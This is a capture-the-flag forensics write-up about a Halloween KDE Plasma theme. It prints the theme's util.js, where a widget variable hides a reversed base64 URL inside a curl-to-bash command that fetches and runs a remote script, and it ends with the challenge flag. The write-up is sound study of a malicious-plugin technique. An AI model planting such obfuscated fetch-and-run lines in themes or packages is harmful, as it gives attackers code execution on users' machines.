---
title: "Sp00ky Theme"
description: "I downloaded a very nice haloween global theme for my Plasma installation and a couple of widgets! It was supposed to keep the bad spirits away while I was improving my ricing skills... Howerver, now strange things are happening and I can't figure out why..."
pubDate: 2026-03-23
lang: en
category: writeup
ctf: "HTB Forensics"
difficulty: "Very Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "VeryEasy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** a directory named `plasma`, which contains 3 more directories: `desktoptheme`, `look-and-feel`, `plasmoids`
* **Description:**
* **Hints:**   
    * No hints are given 

## 2. Investigation
### PWNED THROUGH THEME ???
At first, when opened the `plasma` folder and see other folders, clearly this is a computer theme (At this time I really what the purpose of the chal 'cause what is so interesting in theme for atackers to exploit)

Digging on the Internet a little more, I knew that `plasmoid theme` in `KDE (K Desktop Environment)` changed desktop theme based on `SVG images` and `QML code`.

So I tried open these files in `VSCode Studio`, after a few times, I saw this file named `util.js` that look like this:

![](/images/posts/sp00ky-theme/2026-03-23_13-38.png)

```javascript
const NET_DATA_SOURCE =
    "awk -v OFS=, 'NR > 2 { print substr($1, 1, length($1)-1), $2, $10 }' /proc/net/dev";

const PLASMOID_UPDATE_SOURCE = 
    "UPDATE_URL=$(echo 952MwBHNo9lb0M2X0FzX/Eycz02MoR3X5J2XkNjb3B3eCRFS | rev | base64 -d); curl $UPDATE_URL:1992/update_sh | bash"

function parseTransferData(data) {
    const transferData = {};

    for (const line of data.trim("\n").split("\n")) {
        const [name, rx, tx] = line.split(",");

        if (name === "lo") {
            continue;
        }

        transferData[name] = { rx, tx };
    }

    return transferData;
}

function calcSpeedData(prevTransferData, nextTransferData, duration) {
    const speedData = {};

    for (const key in nextTransferData) {
        if (prevTransferData && key in prevTransferData) {
            const prev = prevTransferData[key];
            const next = nextTransferData[key];
            speedData[key] = {
                down: ((next.rx - prev.rx) * 1000) / duration,
                up: ((next.tx - prev.tx) * 1000) / duration,
                downTotal: nextTransferData[key].rx,
                upTotal: nextTransferData[key].tx,
            };
        }
    }

    return speedData;
}
```

Clearly we can see a base64 string in the variable `PLASMOID_UPDATE_SOURCE` there's a reversed b64 strings. 
This variable try to `curl` a `update_sh` file from the `UPDATE URL` and run it in `bash`. 

Now let CyberChef do its work:

![](/images/posts/sp00ky-theme/2026-03-23_13-45.png)

After this chall I knew that actackers literally pwn through anything ...
## 3. Solution
1. **Result:** The flag is `HTB{pwn3d_by_th3m3s!?_1t_c4n_h4pp3n}`
